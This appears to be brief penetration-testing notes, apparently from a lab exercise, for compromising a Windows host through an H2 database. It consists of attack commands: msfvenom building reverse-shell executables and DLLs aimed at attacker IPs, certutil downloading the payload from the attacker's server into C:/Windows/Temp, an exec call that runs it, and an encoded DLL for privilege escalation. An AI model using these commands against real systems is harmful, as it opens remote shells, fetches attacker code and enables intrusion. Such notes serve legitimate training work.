select h2version()
cve
```
msfvenom -p windows/x64/shell_reverse_tcp -f exe -o shell.exe LHOST=192.168.118.3 LPORT=8082
```
```
"certutil -urlcache -split -f http://192.168.45.245/shell.exe C:/Windows/Temp/shell.exe"
```

```
exec("C:/Windows/Temp/shell.exe")
```

```ps1
msfvenom -p windows/x64/shell_reverse_tcp -f dll -o shell.dll LHOST=192.168.45.245 LPORT=4444


"certutil -urlcache -split -f http://192.168.45.245/shell.dll C:/Windows/Temp/shell.dll"```


msfvenom -p windows/shell_reverse_tcp LHOST=kali-vpn-ip LPORT=kali-tcp-port -f dll -a x86 --platform windows -e x86/xor_dynamic -b '\x00' -o 0xBEN_privesc.dll